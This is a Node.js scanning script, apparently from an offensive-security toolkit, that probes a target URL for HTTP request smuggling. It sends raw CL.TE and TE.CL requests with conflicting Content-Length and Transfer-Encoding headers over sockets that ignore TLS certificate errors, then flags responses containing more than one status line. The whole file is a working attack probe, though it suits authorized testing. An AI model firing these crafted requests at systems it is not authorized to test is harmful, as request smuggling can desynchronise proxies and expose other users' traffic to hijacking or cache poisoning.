#!/usr/bin/env node
import { installWebAuth, rawAuthHeaderLines } from "./_web_auth.mjs";
installWebAuth();
// web_smuggle_scan.mjs — HTTP 请求走私探测（CL.TE / TE.CL 歧义请求差异对比）
// 用法: node tools/attacks/web_smuggle_scan.mjs <http(s)://target/path> [--json]
import net from "node:net";
import tls from "node:tls";
import { createHash, randomBytes } from "node:crypto";

const args = process.argv.slice(2);
const target = args.find((a) => !a.startsWith("--"));
const jsonMode = args.includes("--json");
if (!target) { console.error("用法: node tools/attacks/web_smuggle_scan.mjs <http(s)://target/path> [--json]"); process.exit(2); }
let u; try { u = new URL(target); } catch { console.error("invalid url"); process.exit(2); }
const port = Number(u.port) || (u.protocol === "https:" ? 443 : 80);
const host = u.hostname;
const path = u.pathname + u.search;

function rawSend(payload, timeoutMs = 4000) {
  return new Promise((resolve) => {
    const socket = u.protocol === "https:" ? tls.connect({ host, port, servername: host, rejectUnauthorized: false }) : net.connect(port, host);
    const chunks = [];
    let done = false;
    const finish = () => { if (done) return; done = true; try { socket.destroy(); } catch {} resolve(Buffer.concat(chunks).toString("latin1")); };
    const timer = setTimeout(finish, timeoutMs);
    socket.on("connect", () => { try { socket.write(payload); } catch {} });
    socket.on("data", (d) => chunks.push(d));
    socket.on("end", () => { clearTimeout(timer); finish(); });
    socket.on("close", () => { clearTimeout(timer); finish(); });
    socket.on("error", () => { clearTimeout(timer); finish(); });
  });
}
const authLines = rawAuthHeaderLines();
const baselineReq = `GET ${path} HTTP/1.1\r\nHost: ${u.host}\r\n${authLines}Connection: close\r\n\r\n`;
const baseline = await rawSend(baselineReq);
const baselineStatus = (baseline.match(/HTTP\/1\.[01] (\d{3})/) || [])[1] || "none";

// CL.TE: front-end uses Transfer-Encoding, backend uses Content-Length
const clte = `POST ${path} HTTP/1.1\r\nHost: ${u.host}\r\n${authLines}Content-Length: 6\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\nG`;
const clteRes = await rawSend(clte);
// TE.CL
const tecl = `POST ${path} HTTP/1.1\r\nHost: ${u.host}\r\n${authLines}Content-Length: 3\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n8\r\nSMUGGLED\r\n0\r\n\r\n`;
const teclRes = await rawSend(tecl);

function analyze(name, text) {
  const statuses = [...text.matchAll(/HTTP\/1\.[01] (\d{3})/g)].map((x) => x[1]);
  const suspicious = statuses.length > 1 || (statuses.length === 1 && statuses[0] !== baselineStatus && /HTTP\/1\.[01] (?:200|301|302|400|403|404|500)/.test(text) && /request smuggling|bad request|invalid|chunk/i.test(text) === false && false);
  return { name, bytes: text.length, statuses, firstLine: (text.split(/\r?\n/)[0] || "").slice(0, 100), suspicious: statuses.length > 1 };
}
const checks = [analyze("cl.te", clteRes), analyze("te.cl", teclRes)];
const findings = checks.filter((c) => c.suspicious).map((c) => ({ type: "request-smuggling-suspect", variant: c.name, statuses: c.statuses, bytes: c.bytes }));
const out = { target, baselineStatus, baselineBytes: baseline.length, checks, findings, verdict: findings.length ? "smuggle-suspect" : "no-finding", note: "多响应(2+ HTTP 状态行)视为疑似；单响应差异需人工复核" };
if (jsonMode) console.log(JSON.stringify(out, null, 2));
else {
  console.log(`SMUGGLE-SCAN ${target} baseline=${baselineStatus} findings=${findings.length}`);
  for (const c of checks) console.log(`  ${c.name}: statuses=${c.statuses.join(",") || "none"} bytes=${c.bytes} suspicious=${c.suspicious}`);
}
